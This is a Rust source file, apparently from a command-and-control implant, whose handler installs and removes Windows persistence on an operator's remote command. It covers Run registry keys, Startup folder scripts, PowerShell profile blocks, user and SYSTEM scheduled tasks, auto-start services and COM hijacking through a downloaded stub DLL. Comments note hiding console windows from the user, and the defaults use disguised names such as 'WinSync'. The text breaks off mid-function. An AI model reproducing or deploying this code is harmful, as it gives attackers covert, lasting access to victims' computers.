//! Persistence mechanism install/remove handlers.

#![allow(dead_code)]

use std::path::{Path, PathBuf};

use red_cell_common::demon::PhantomPersistOp;
use tracing::warn;

use super::{
    PluginResult, error_output_response, parse_bytes_le, parse_u32_le, text_output_response,
};

// ─── COMMAND_PERSIST (3000) ─────────────────────────────────────────────────

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum SpecterPersistMethod {
    /// 注册表 `HKCU\...\CurrentVersion\Run` 值：用户登录时由 Explorer 拉起。
    RegistryRunKey = 1,
    /// 启动文件夹里的 `.cmd`：用户登录时由 Explorer 执行。
    StartupFolder = 2,
    /// PowerShell 配置文件里的标记块：用户下次打开 PowerShell 时执行。
    PowerShellProfile = 3,
    /// 计划任务，当前用户登录时触发（`/sc onlogon`），不需要管理员。
    ScheduledTaskUser = 4,
    /// 计划任务，开机时以 SYSTEM 身份触发（`/sc onstart /ru SYSTEM`），需要管理员令牌。
    ScheduledTaskSystem = 5,
    /// Windows 服务，开机自启（`SERVICE_AUTO_START`），需要管理员令牌。
    Service = 6,
    /// COM 劫持：覆盖当前用户下的 CLSID，Explorer 登录后实例化该对象时加载载荷。
    ComHijack = 7,
}

impl TryFrom<u32> for SpecterPersistMethod {
    type Error = &'static str;

    fn try_from(value: u32) -> Result<Self, Self::Error> {
        match value {
            1 => Ok(Self::RegistryRunKey),
            2 => Ok(Self::StartupFolder),
            3 => Ok(Self::PowerShellProfile),
            4 => Ok(Self::ScheduledTaskUser),
            5 => Ok(Self::ScheduledTaskSystem),
            6 => Ok(Self::Service),
            7 => Ok(Self::ComHijack),
            _ => Err("unknown persist method"),
        }
    }
}

/// 仅测试构建使用的缺省 PowerShell profile 标记。
#[cfg(test)]
pub(super) const DEFAULT_PS_MARKER: &str = "# win-sync:managed";
/// 仅测试构建使用的缺省 Run 值名。
#[cfg(test)]
pub(super) const DEFAULT_RUN_VALUE_NAME: &str = "WinSync";
/// 仅测试构建使用的缺省启动脚本名。
#[cfg(test)]
pub(super) const DEFAULT_STARTUP_FILE_NAME: &str = "WinSync.cmd";

/// 当前用户计划任务的名称：`schtasks /tn` 与「任务计划程序」里看到的是同一个值。
#[cfg(test)]
const DEFAULT_TASK_USER_NAME: &str = "WinSync";

/// SYSTEM 计划任务的名称：必须和当前用户任务分开。
/// 两个作用域在任务计划程序里都落在同一个根目录，同名就是互相覆盖；
/// 分开命名后两种持久化可以同时存在，卸载也各删各的。
#[cfg(test)]
const DEFAULT_TASK_SYSTEM_NAME: &str = "WinSyncSystem";

/// 按触发器作用域取任务名；安装、删除、回传文案共用这一份映射，避免三处手写不一致。
fn scheduled_task_name(scope: ScheduledTaskScope) -> String {
    match scope {
        ScheduledTaskScope::CurrentUser => names().task_user,
        ScheduledTaskScope::System => names().task_system,
    }
}

/// Windows 服务短名：SCM 内部标识，创建后不能改，删除也必须用同一个名字。
#[cfg(test)]
const DEFAULT_SERVICE_NAME: &str = "WinSync";

/// Windows 服务显示名：services.msc 里给人看的名字，和短名分开便于操作员辨认。
#[cfg(test)]
const DEFAULT_SERVICE_DISPLAY_NAME: &str = "Windows Sync Service";

/// 被覆盖的 COM 类 id：`{42aedc87-2188-41fd-b9a3-0c966feabec1}`（MruPidlList）。
/// Explorer 在用户登录后会创建该对象，因此 HKCU 下的同名 CLSID 覆盖会在登录后生效。
#[cfg(test)]
const DEFAULT_COM_CLSID: &str = "{42aedc87-2188-41fd-b9a3-0c966feabec1}";

// COM stub DLL 由 master 在安装 COM 劫持时随 Persist 指令下发（不再内嵌在 agent 中）。
// 源在 `agent/specter/com-stub`；master 侧资产在 `app/assets/com_stub.dll`。

/// stub DLL 落盘文件名。`InprocServer32` 只能指向 DLL，这是 COM 规范，不能改成 exe。
#[cfg(test)]
pub(super) const DEFAULT_STUB_DLL_NAME: &str = "winstub.dll";

/// stub 读取的配置文件：第一行非注释内容是完整载荷命令行。
#[cfg(test)]
pub(super) const DEFAULT_STUB_INI_NAME: &str = "winstub.cfg";

/// 启动外部命令时不弹黑窗的进程创建标志（Win32 Process Creation Flags 的 `CREATE_NO_WINDOW`）。
/// 不设置的话 schtasks.exe 会闪一下控制台，等于告诉用户「有人在本机动手」。
#[cfg(windows)]
const CREATE_NO_WINDOW: u32 = 0x0800_0000;

/// 历史 `.sct` 文件名：旧版把 COM 劫持指到 scriptlet，现已改走 stub DLL，
/// 该常量只用于卸载时清理老机器上的残留文件。
#[cfg(test)]
pub(super) const DEFAULT_SCT_NAME: &str = "WinSync.sct";

/// 缺省数据目录名（master 未下发 data_dir 时使用）。
#[cfg(test)]
const DEFAULT_DATA_DIR: &str = "WinSync";

/// 每次持久化操作由 master 通过 TLV spec 下发的名称集合（缺省 = 现有常量）。
#[derive(Clone, Debug)]
pub(super) struct PersistNames {
    run_value: String,
    startup_file: String,
    ps_marker: String,
    task_user: String,
    task_system: String,
    service_name: String,
    service_display: String,
    data_dir: String,
    sct_name: String,
    stub_dll_name: String,
    stub_ini_name: String,
    com_clsid: String,
}

/// 仅测试构造缺少活跃 spec 时的基准名称；生产构建必须由 master 下发。
#[cfg(test)]
impl Default for PersistNames {
    fn default() -> Self {
        Self {
            run_value: DEFAULT_RUN_VALUE_NAME.to_owned(),
            startup_file: DEFAULT_STARTUP_FILE_NAME.to_owned(),
            ps_marker: DEFAULT_PS_MARKER.to_owned(),
            task_user: DEFAULT_TASK_USER_NAME.to_owned(),
            task_system: DEFAULT_TASK_SYSTEM_NAME.to_owned(),
            service_name: DEFAULT_SERVICE_NAME.to_owned(),
            service_display: DEFAULT_SERVICE_DISPLAY_NAME.to_owned(),
            data_dir: DEFAULT_DATA_DIR.to_owned(),
            sct_name: DEFAULT_SCT_NAME.to_owned(),
            stub_dll_name: DEFAULT_STUB_DLL_NAME.to_owned(),
            stub_ini_name: DEFAULT_STUB_INI_NAME.to_owned(),
            com_clsid: DEFAULT_COM_CLSID.to_owned(),
        }
    }
}

std::thread_local! {
    static ACTIVE_PERSIST_NAMES: std::cell::RefCell<Option<PersistNames>> =
        const { std::cell::RefCell::new(None) };
}

fn names() -> PersistNames {
    if let Some(names) = ACTIVE_PERSIST_NAMES.with(|cell| cell.borrow().clone()) {
        return names;
    }
    #[cfg(test)]
    {
        PersistNames::default()
    }
    #[cfg(not(test))]
    {
        panic!("persistence name spec not installed")
    }
}

/// 当前持久化操作使用的名称集合；作用域结束恢复进入前的值。
pub(super) struct PersistNamesGuard {
    /// 进入本次作用域之前的名称集合，供嵌套调用结束后恢复。
    previous: Option<PersistNames>,
}

impl Drop for PersistNamesGuard {
    fn drop(&mut self) {
        let previous = self.previous.take();
        ACTIVE_PERSIST_NAMES.with(|cell| *cell.borrow_mut() = previous);
    }
}

/// 安装本次操作的名称集合（仅在当前线程生效）。
pub(super) fn install_persist_names(value: PersistNames) -> PersistNamesGuard {
    let previous = ACTIVE_PERSIST_NAMES.with(|cell| cell.borrow_mut().replace(value));
    PersistNamesGuard { previous }
}

/// TLV spec magic（`CommandPersist` / `CommandUninstall` 尾部 blob 的开头）。
pub(super) const PERSIST_SPEC_MAGIC: &[u8; 4] = b"PSP1";

/// 当前 TLV spec 版本；未知版本按无效 spec 处理，不回退默认名称。
pub(super) const PERSIST_SPEC_VERSION: u8 = 1;

/// TLV tag：注册表 Run 值名。
pub(super) const PERSIST_TAG_RUN_VALUE: u8 = 1;
/// TLV tag：启动目录脚本文件名。
pub(super) const PERSIST_TAG_STARTUP_FILE: u8 = 2;
/// TLV tag：PowerShell profile 标记。
pub(super) const PERSIST_TAG_PS_MARKER: u8 = 3;
/// TLV tag：当前用户计划任务名。
pub(super) const PERSIST_TAG_TASK_USER: u8 = 4;
/// TLV tag：SYSTEM 计划任务名。
pub(super) const PERSIST_TAG_TASK_SYSTEM: u8 = 5;
/// TLV tag：服务短名。
pub(super) const PERSIST_TAG_SERVICE_NAME: u8 = 6;
/// TLV tag：服务显示名。
pub(super) const PERSIST_TAG_SERVICE_DISPLAY: u8 = 7;
/// TLV tag：`%LOCALAPPDATA%` 下的数据目录名。
pub(super) const PERSIST_TAG_DATA_DIR: u8 = 8;
/// TLV tag：历史 `.sct` 清理文件名。
pub(super) const PERSIST_TAG_SCT_NAME: u8 = 9;
/// TLV tag：COM stub DLL 文件名。
pub(super) const PERSIST_TAG_STUB_DLL_NAME: u8 = 10;
/// TLV tag：COM stub INI 文件名。
pub(super) const PERSIST_TAG_STUB_INI_NAME: u8 = 11;
/// TLV tag：COM 劫持 CLSID。
pub(super) const PERSIST_TAG_COM_CLSID: u8 = 12;

/// 解析 `PSP1` TLV：`[magic 4][version 1][tag u8][len u16 LE][utf8]*`。
pub(super) fn parse_persist_names(blob: &[u8]) -> Option<PersistNames> {
    if !blob.starts_with(&PERSIST_SPEC_MAGIC[..])
        || blob.get(4).copied() != Some(PERSIST_SPEC_VERSION)
    {
        return None;
    }
    let mut spec = PersistNames {
        run_value: String::new(),
        startup_file: String::new(),
        ps_marker: String::new(),
        task_user: String::new(),
        task_system: String::new(),
        service_name: String::new(),
        service_display: String::new(),
        data_dir: String::new(),
        sct_name: String::new(),
        stub_dll_name: String::new(),
        stub_ini_name: String::new(),
        com_clsid: String::new(),
    };
    let mut offset = 5usize; // 4 magic + 1 version
    while offset + 3 <= blob.len() {
        let tag = blob[offset];
        let len = u16::from_le_bytes([blob[offset + 1], blob[offset + 2]]) as usize;
        offset += 3;
        if offset + len > blob.len() {
            break;
        }
        let Ok(text) = std::str::from_utf8(&blob[offset..offset + len]) else {
            break;
        };
        match tag {
            PERSIST_TAG_RUN_VALUE => spec.run_value = text.to_owned(),
            PERSIST_TAG_STARTUP_FILE => spec.startup_file = text.to_owned(),
            PERSIST_TAG_PS_MARKER => spec.ps_marker = text.to_owned(),
            PERSIST_TAG_TASK_USER => spec.task_user = text.to_owned(),
            PERSIST_TAG_TASK_SYSTEM => spec.task_system = text.to_owned(),
            PERSIST_TAG_SERVICE_NAME => spec.service_name = text.to_owned(),
            PERSIST_TAG_SERVICE_DISPLAY => spec.service_display = text.to_owned(),
            PERSIST_TAG_DATA_DIR => spec.data_dir = text.to_owned(),
            PERSIST_TAG_SCT_NAME => spec.sct_name = text.to_owned(),
            PERSIST_TAG_STUB_DLL_NAME => spec.stub_dll_name = text.to_owned(),
            PERSIST_TAG_STUB_INI_NAME => spec.stub_ini_name = text.to_owned(),
            PERSIST_TAG_COM_CLSID => spec.com_clsid = text.to_owned(),
            _ => {}
        }
        offset += len;
    }
    let complete = [
        &spec.run_value,
        &spec.startup_file,
        &spec.ps_marker,
        &spec.task_user,
        &spec.task_system,
        &spec.service_name,
        &spec.service_display,
        &spec.data_dir,
        &spec.sct_name,
        &spec.stub_dll_name,
        &spec.stub_ini_name,
        &spec.com_clsid,
    ]
    .iter()
    .all(|value| !value.is_empty());
    complete.then_some(spec)
}

/// SCM 的 `DELETE` 访问位（WinNT.h 的 `DELETE` = 0x00010000）。
/// windows-sys 的 Services 模块没有导出这个常量，因此在这里显式定义并注释出处。
#[cfg(windows)]
const SERVICE_DELETE_ACCESS: u32 = 0x0001_0000;

/// 计划任务的触发器身份：决定注册位置和需要的权限。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum ScheduledTaskScope {
    /// 当前用户登录时运行（`/sc onlogon`）；写用户任务库，不需要管理员。
    CurrentUser,
    /// 开机时以 SYSTEM 身份运行（`/sc onstart /ru SYSTEM`）；需要管理员令牌，否则 schtasks 报拒绝访问。
    System,
}

#[derive(Debug, Clone)]
struct PersistPaths {
    registry_run_value: PathBuf,
    startup_script: PathBuf,
    powershell_profile: PathBuf,
    /// 历史 `.sct` 残留位置：只为卸载时清理旧版本，不再写入。
    #[cfg(any(windows, test))]
    com_scriptlet: PathBuf,
    /// COM 劫持用的 stub DLL（注册表 `InprocServer32` 指向它）。
    #[cfg(any(windows, test))]
    com_stub_dll: PathBuf,
    /// stub 读取的配置：第一行是完整载荷命令行。
    #[cfg(any(windows, test))]
    com_stub_ini: PathBuf,
    /// 以下三个 stub 路径只服务测试替身，生产构建不会创建这些文件。
    #[cfg(test)]
    scheduled_task_stub: PathBuf,
    #[cfg(test)]
    service_stub: PathBuf,
    #[cfg(test)]
    com_hijack_stub: PathBuf,
}

/// Handle `CommandPersist` (ID 3000): install or remove a Windows persistence mechanism.
///
/// Incoming payload (LE):
/// `[method: u32][op: u32][command: bytes?]`
///
/// The `command` field is a UTF-8 length-prefixed byte string and is only present for
/// install requests. Success emits `CommandOutput`; failures emit `BeaconOutput /
/// ErrorMessage`, mirroring how the teamserver surfaces operator task output.
pub(super) fn handle_persist(payload: &[u8]) -> PluginResult {
    let mut offset = 0;

    let method_raw = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandPersist: failed to parse method: {e}");
            return error_output_response(&format!("CommandPersist: failed to parse method: {e}"));
        }
    };

    let op_raw = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandPersist: failed to parse operation: {e}");
            return error_output_response(&format!(
                "CommandPersist: failed to parse operation: {e}"
            ));
        }
    };

    let method = match SpecterPersistMethod::try_from(method_raw) {
        Ok(v) => v,
        Err(_) => {
            return error_output_response(&format!("unknown persist method {method_raw}"));
        }
    };

    let op = match PhantomPersistOp::try_from(op_raw) {
        Ok(v) => v,
        Err(_) => {
            return error_output_response(&format!("unknown persist operation {op_raw}"));
        }
    };

    let command = match op {
        PhantomPersistOp::Install => match parse_bytes_le(payload, &mut offset) {
            Ok(bytes) => {
                let text = String::from_utf8_lossy(&bytes).trim().to_string();
                if text.is_empty() {
                    return error_output_response("persist install command cannot be empty");
                }
                text
            }
            Err(e) => {
                warn!("CommandPersist: failed to parse install command: {e}");
                return error_output_response(&format!(
                    "CommandPersist: failed to parse install command: {e}"
                ));
            }
        },
        PhantomPersistOp::Remove => String::new(),
    };

    // master 可在 command 之后追加 `[len u32][PSP1 TLV spec]`（安装/卸载都可带）；
    // COM 劫持安装再追加 `[len u32][stub dll]`。旧版不带 spec 时继续使用默认名称。
    let mut active_names = None;
    let mut com_stub = Vec::new();
    match op {
        PhantomPersistOp::Install => {
            if let Ok(first) = parse_bytes_le(payload, &mut offset) {
                if first.starts_with(&PERSIST_SPEC_MAGIC[..]) {
                    let Some(parsed) = parse_persist_names(&first) else {
                        return error_output_response("invalid persistence name spec");
                    };
                    active_names = Some(parsed);
                    if matches!(method, SpecterPersistMethod::ComHijack)
                        && let Ok(stub) = parse_bytes_le(payload, &mut offset)
                    {
                        com_stub = stub;
                    }
                } else if matches!(method, SpecterPersistMethod::ComHijack) {
                    // 旧格式：command 之后直接就是 stub DLL。
                    com_stub = first;
                }
            }
        }
        PhantomPersistOp::Remove => {
            if let Ok(first) = parse_bytes_le(payload, &mut offset)
                && first.starts_with(&PERSIST_SPEC_MAGIC[..])
            {
                let Some(parsed) = parse_persist_names(&first) else {
                    return error_output_response("invalid persistence name spec");
                };
                active_names = Some(parsed);
            }
        }
    }
    if matches!(method, SpecterPersistMethod::ComHijack)
        && matches!(op, PhantomPersistOp::Install)
        && com_stub.is_empty()
    {
        return error_output_response("COM hijack install missing stub DLL (expected from master)");
    }

    // spec 只在本次调用期间生效，返回前由 guard 恢复，避免名称泄漏到后续任务。
    let Some(names) = active_names else {
        return error_output_response(
            "CommandPersist missing persistence name spec (expected from master)",
        );
    };
    let _names_guard = install_persist_names(names);

    let result = match method {
        SpecterPersistMethod::RegistryRunKey => persist_registry_run_key(op, &command),
        SpecterPersistMethod::StartupFolder => persist_startup_folder(op, &command),
        SpecterPersistMethod::PowerShellProfile => persist_powershell_profile(op, &command),
        SpecterPersistMethod::ScheduledTaskUser => {
            persist_scheduled_task(op, &command, ScheduledTaskScope::CurrentUser)
        }
        SpecterPersistMethod::ScheduledTaskSystem => {
            persist_scheduled_task(op, &command, ScheduledTaskScope::System)
        }
        SpecterPersistMethod::Service => persist_service(op, &command),
        SpecterPersistMethod::ComHijack => persist_com_hijack(op, &command, &com_stub),
    };

    match result {
        Ok(message) => text_output_response(&message),
        Err(message) => error_output_response(&message),
    }
}

pub(super) fn persist_registry_run_key(
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    match persist_registry_run_key_impl(op, command) {
        Ok(message) => Ok(message),
        Err(message) => Err(format!("registry run key persistence failed: {message}")),
    }
}

pub(super) fn persist_startup_folder(
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    let paths = persist_paths()?;
    let script_path = paths.startup_script;

    match op {
        PhantomPersistOp::Install => {
            if let Some(existing) = read_existing_text(&script_path)?
                && existing == startup_script_contents(command)
            {
                return Ok(format!(
                    "startup folder persistence already present at {}",
                    script_path.display()
                ));
            }

            write_text_file(&script_path, &startup_script_contents(command))?;
            Ok(format!("startup folder persistence installed at {}", script_path.display()))
        }
        PhantomPersistOp::Remove => {
            if !script_path.exists() {
                return Ok(format!(
                    "startup folder persistence not found at {}",
                    script_path.display()
                ));
            }
            std::fs::remove_file(&script_path)
                .map_err(|e| format!("remove {}: {e}", script_path.display()))?;
            Ok(format!("startup folder persistence removed from {}", script_path.display()))
        }
    }
}

pub(super) fn persist_powershell_profile(
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    let current_names = names();
    let ps_marker = current_names.ps_marker.as_str();
    let paths = persist_paths()?;
    let profile_path = paths.powershell_profile;
    let begin_marker = format!("# BEGIN {ps_marker}");
    let end_marker = format!("# END {ps_marker}");

    let existing = read_existing_text(&profile_path)?.unwrap_or_default();

    match op {
        PhantomPersistOp::Install => {
            if existing.contains(&begin_marker) {
                let stored = extract_delimited_command(&existing, &begin_marker, &end_marker);
                if stored.as_deref() == Some(command) {
                    return Ok(format!(
                        "PowerShell profile persistence already present at {}",
                        profile_path.display()
                    ));
                }
                // Command changed — replace the existing block.
                let without_block = remove_delimited_block(&existing, &begin_marker, &end_marker);
                let block = format!("\n{begin_marker}\n{command}\n{end_marker}\n");
                write_text_file(&profile_path, &format!("{without_block}{block}"))?;
                return Ok(format!(
                    "PowerShell profile persistence updated at {}",
                    profile_path.display()
                ));
            }

            let block = format!("\n{begin_marker}\n{command}\n{end_marker}\n");
            write_text_file(&profile_path, &format!("{existing}{block}"))?;
            Ok(format!("PowerShell profile persistence installed at {}", profile_path.display()))
        }
        PhantomPersistOp::Remove => {
            if !existing.contains(&begin_marker) {
                return Ok(format!(
                    "PowerShell profile persistence not found at {}",
                    profile_path.display()
                ));
            }

            let new_content = remove_delimited_block(&existing, &begin_marker, &end_marker);
            write_text_file(&profile_path, &new_content)?;
            Ok(format!("PowerShell profile persistence removed from {}", profile_path.display()))
        }
    }
}

fn startup_script_contents(command: &str) -> String {
    format!("@echo off\r\n{command}\r\n")
}

fn remove_delimited_block(text: &str, begin: &str, end: &str) -> String {
    let mut result = String::with_capacity(text.len());
    let mut inside = false;

    for line in text.lines() {
        if line.trim() == begin {
            inside = true;
            continue;
        }
        if inside {
            if line.trim() == end {
                inside = false;
            }
            continue;
        }
        result.push_str(line);
        result.push('\n');
    }

    result
}

/// Returns the content between `begin` and `end` marker lines (exclusive), joined with `\n`.
/// Returns `None` when the begin marker is not found.
fn extract_delimited_command(text: &str, begin: &str, end: &str) -> Option<String> {
    let mut inside = false;
    let mut lines: Vec<&str> = Vec::new();

    for line in text.lines() {
        if line.trim() == begin {
            inside = true;
            continue;
        }
        if inside {
            if line.trim() == end {
                break;
            }
            lines.push(line);
        }
    }

    if inside || !lines.is_empty() { Some(lines.join("\n")) } else { None }
}

fn read_existing_text(path: &Path) -> Result<Option<String>, String> {
    if !path.exists() {
        return Ok(None);
    }
    std::fs::read_to_string(path).map(Some).map_err(|e| format!("read {}: {e}", path.display()))
}

pub(super) fn write_text_file(path: &Path, contents: &str) -> Result<(), String> {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).map_err(|e| format!("create {}: {e}", parent.display()))?;
    }
    std::fs::write(path, contents).map_err(|e| format!("write {}: {e}", path.display()))
}

fn persist_paths() -> Result<PersistPaths, String> {
    let current_names = names();
    let run_value = current_names.run_value.as_str();
    let startup_file = current_names.startup_file.as_str();
    let sct_name = current_names.sct_name.as_str();
    let stub_dll_name = current_names.stub_dll_name.as_str();
    let stub_ini_name = current_names.stub_ini_name.as_str();
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return Ok(paths);
    }

    #[cfg(windows)]
    {
        let appdata = std::env::var_os("APPDATA").ok_or_else(|| "APPDATA not set".to_string())?;
        let userprofile =
            std::env::var_os("USERPROFILE").ok_or_else(|| "USERPROFILE not set".to_string())?;

        let startup_script = PathBuf::from(&appdata)
            .join("Microsoft\\Windows\\Start Menu\\Programs\\Startup")
            .join(startup_file);
        let powershell_profile = PathBuf::from(&userprofile)
            .join("Documents\\WindowsPowerShell\\Microsoft.PowerShell_profile.ps1");
        // COM 劫持只写 HKCU，影响范围仅限当前用户，脚本文件放用户本地目录即可，不需要管理员。
        let localappdata = std::env::var_os("LOCALAPPDATA")
            .map(PathBuf::from)
            .unwrap_or_else(|| PathBuf::from(&userprofile).join("AppData\\Local"));
        let data_dir = localappdata.join(&names().data_dir);

        Ok(PersistPaths {
            registry_run_value: PathBuf::from(format!(
                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\{run_value}"
            )),
            startup_script,
            powershell_profile,
            #[cfg(any(windows, test))]
            com_scriptlet: data_dir.join(sct_name),
            #[cfg(any(windows, test))]
            com_stub_dll: data_dir.join(stub_dll_name),
            #[cfg(any(windows, test))]
            com_stub_ini: data_dir.join(stub_ini_name),
            #[cfg(test)]
            scheduled_task_stub: data_dir.join("schtasks.stub"),
            #[cfg(test)]
            service_stub: data_dir.join("service.stub"),
            #[cfg(test)]
            com_hijack_stub: data_dir.join("com_hijack.stub"),
        })
    }

    #[cfg(not(windows))]
    {
        Err("CommandPersist is only available on Windows builds".to_string())
    }
}

#[cfg(windows)]
#[allow(unsafe_code)]
fn persist_registry_run_key_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    let current_names = names();
    let run_value = current_names.run_value.as_str();
    // Tests redirect persistence into a temporary directory (see `TestPersistGuard`).
    // Honour that override so the suite never touches the real `HKCU\...\Run` key,
    // which requires write access and would leak state across runs.
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_registry_run_key_stub(&paths.registry_run_value, op, command);
    }

    use windows_sys::Win32::Foundation::ERROR_FILE_NOT_FOUND;
    use windows_sys::Win32::System::Registry::{
        HKEY, HKEY_CURRENT_USER, KEY_QUERY_VALUE, KEY_SET_VALUE, KEY_WOW64_64KEY, KEY_WRITE,
        REG_OPTION_NON_VOLATILE, REG_SZ, RRF_RT_REG_SZ, RegCloseKey, RegCreateKeyExW,
        RegDeleteValueW, RegGetValueW, RegSetValueExW,
    };

    let subkey: Vec<u16> =
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run\0".encode_utf16().collect();
    let value_name: Vec<u16> = format!("{run_value}\0").encode_utf16().collect();

    let mut key: HKEY = core::ptr::null_mut();
    let status = unsafe {
        RegCreateKeyExW(
            HKEY_CURRENT_USER,
            subkey.as_ptr(),
            0,
            core::ptr::null_mut(),
            REG_OPTION_NON_VOLATILE,
            // RegGetValueW 需要 KEY_QUERY_VALUE，RegSetValueExW 需要 KEY_SET_VALUE；
            // 缺少查询权限时，真实 Windows 上任何「先查后写」都会返回 ERROR_ACCESS_DENIED。
            KEY_WRITE | KEY_QUERY_VALUE | KEY_SET_VALUE | KEY_WOW64_64KEY,
            core::ptr::null(),
            &mut key,
            core::ptr::null_mut(),
        )
    };
    if status != 0 {
        return Err(format!("RegCreateKeyExW failed with {status}"));
    }

    fn query_registry_string(key: HKEY, value_name: &[u16]) -> Result<Option<String>, String> {
        let mut required = 0u32;
        let status = unsafe {
            RegGetValueW(
                key,
                core::ptr::null(),
                value_name.as_ptr(),
                RRF_RT_REG_SZ,
                core::ptr::null_mut(),
                core::ptr::null_mut(),
                &mut required,
            )
        };

        if status == ERROR_FILE_NOT_FOUND {
            return Ok(None);
        }
        if status != 0 {
            return Err(format!("RegGetValueW(size) failed with {status}"));
        }

        let mut buffer = vec![0u8; required as usize];
        let status = unsafe {
            RegGetValueW(
                key,
                core::ptr::null(),
                value_name.as_ptr(),
                RRF_RT_REG_SZ,
                core::ptr::null_mut(),
                buffer.as_mut_ptr().cast(),
                &mut required,
            )
        };
        if status != 0 {
            return Err(format!("RegGetValueW(data) failed with {status}"));
        }

        let utf16: Vec<u16> =
            buffer.as_chunks::<2>().0.iter().copied().map(u16::from_le_bytes).collect();
        Ok(Some(String::from_utf16_lossy(&utf16).trim_end_matches('\0').to_string()))
    }

    fn set_registry_string(key: HKEY, value_name: &[u16], value: &str) -> Result<(), String> {
        let data: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
        let bytes = data
            .len()
            .checked_mul(2)
            .ok_or_else(|| "registry string length overflow".to_string())?;
        let bytes = u32::try_from(bytes).map_err(|_| "registry string too large".to_string())?;
        let status = unsafe {
            RegSetValueExW(key, value_name.as_ptr(), 0, REG_SZ, data.as_ptr().cast(), bytes)
        };
        if status == 0 { Ok(()) } else { Err(format!("RegSetValueExW failed with {status}")) }
    }

    let result = match op {
        PhantomPersistOp::Install => {
            if let Some(existing) = query_registry_string(key, &value_name)? {
                if existing == command {
                    Ok(format!(
                        "registry run key persistence already present at {}",
                        persist_paths()?.registry_run_value.display()
                    ))
                } else {
                    set_registry_string(key, &value_name, command)?;
                    Ok(format!(
                        "registry run key persistence updated at {}",
                        persist_paths()?.registry_run_value.display()
                    ))
                }
            } else {
                set_registry_string(key, &value_name, command)?;
                Ok(format!(
                    "registry run key persistence installed at {}",
                    persist_paths()?.registry_run_value.display()
                ))
            }
        }
        PhantomPersistOp::Remove => {
            let delete_status = unsafe { RegDeleteValueW(key, value_name.as_ptr()) };
            if delete_status == 0 {
                Ok(format!(
                    "registry run key persistence removed from {}",
                    persist_paths()?.registry_run_value.display()
                ))
            } else if delete_status == ERROR_FILE_NOT_FOUND {
                Ok(format!(
                    "registry run key persistence not found at {}",
                    persist_paths()?.registry_run_value.display()
                ))
            } else {
                Err(format!("RegDeleteValueW failed with {delete_status}"))
            }
        }
    };

    unsafe { RegCloseKey(key) };
    result
}

// 只有 #[cfg(not(windows))] 的 persist_registry_run_key_impl 会调到它，
// Windows 宿主编译时该分支不存在，clippy 误判为死代码。
#[allow(dead_code)]
fn persist_registry_run_key_stub(
    value_path: &std::path::Path,
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    match op {
        PhantomPersistOp::Install => {
            if let Some(existing) = read_existing_text(value_path)?
                && existing == command
            {
                return Ok(format!(
                    "registry run key persistence already present at {}",
                    value_path.display()
                ));
            }
            write_text_file(value_path, command)?;
            Ok(format!("registry run key persistence installed at {}", value_path.display()))
        }
        PhantomPersistOp::Remove => {
            if !value_path.exists() {
                return Ok(format!(
                    "registry run key persistence not found at {}",
                    value_path.display()
                ));
            }
            std::fs::remove_file(value_path)
                .map_err(|e| format!("remove {}: {e}", value_path.display()))?;
            Ok(format!("registry run key persistence removed from {}", value_path.display()))
        }
    }
}

#[cfg(not(windows))]
fn persist_registry_run_key_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    let paths = persist_paths()?;
    persist_registry_run_key_stub(&paths.registry_run_value, op, command)
}

// ─── 计划任务持久化 ──────────────────────────────────────────────────────

pub(super) fn persist_scheduled_task(
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Result<String, String> {
    match persist_scheduled_task_impl(op, command, scope) {
        Ok(message) => Ok(message),
        Err(message) => Err(format!("scheduled task persistence failed: {message}")),
    }
}

/// 把一次 schtasks 调用翻译成参数列表；安装与删除走同一份事实，测试替身和真实执行共用。
#[cfg(any(windows, test))]
fn scheduled_task_arguments(
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Vec<String> {
    match op {
        PhantomPersistOp::Install => {
            // 当前用户登录触发不需要管理员；SYSTEM 开机触发要写系统任务库，必须提权。
            let schedule = match scope {
                ScheduledTaskScope::CurrentUser => "onlogon",
                ScheduledTaskScope::System => "onstart",
            };
            let mut args: Vec<String> = vec![
                "/create".to_string(),
                "/tn".to_string(),
                scheduled_task_name(scope).to_string(),
                "/tr".to_string(),
                command.to_string(),
                "/sc".to_string(),
                schedule.to_string(),
                "/f".to_string(),
            ];
            if scope == ScheduledTaskScope::System {
                args.push("/ru".to_string());
                args.push("SYSTEM".to_string());
                args.push("/rl".to_string());
                args.push("HIGHEST".to_string());
            }
            args
        }
        PhantomPersistOp::Remove => vec![
            "/delete".to_string(),
            "/tn".to_string(),
            scheduled_task_name(scope).to_string(),
            "/f".to_string(),
        ],
    }
}

/// 人话描述触发器，用于回传文案；操作员看到就知道这条持久化靠什么被拉起。
fn describe_scheduled_task(scope: ScheduledTaskScope) -> &'static str {
    match scope {
        ScheduledTaskScope::CurrentUser => "current-user logon",
        ScheduledTaskScope::System => "SYSTEM startup",
    }
}

/// 判断 schtasks 的失败输出是否等价于「任务本来就不存在」。
/// 删除时这种情况必须当成功处理，否则重复卸载会一直报错。
#[cfg(any(windows, test))]
fn scheduled_task_missing(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    lower.contains("cannot find")
        || lower.contains("does not exist")
        || output.contains("找不到")
        || output.contains("不存在")
}

/// 测试替身：把本该传给 schtasks 的参数逐行写进 stub 文件，绝不真调 schtasks。
#[cfg(any(test, not(windows)))]
fn scheduled_task_stub(
    stub_path: &Path,
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Result<String, String> {
    // 替身里「任务存在」就等于 stub 文件存在。删除前先判存在性，
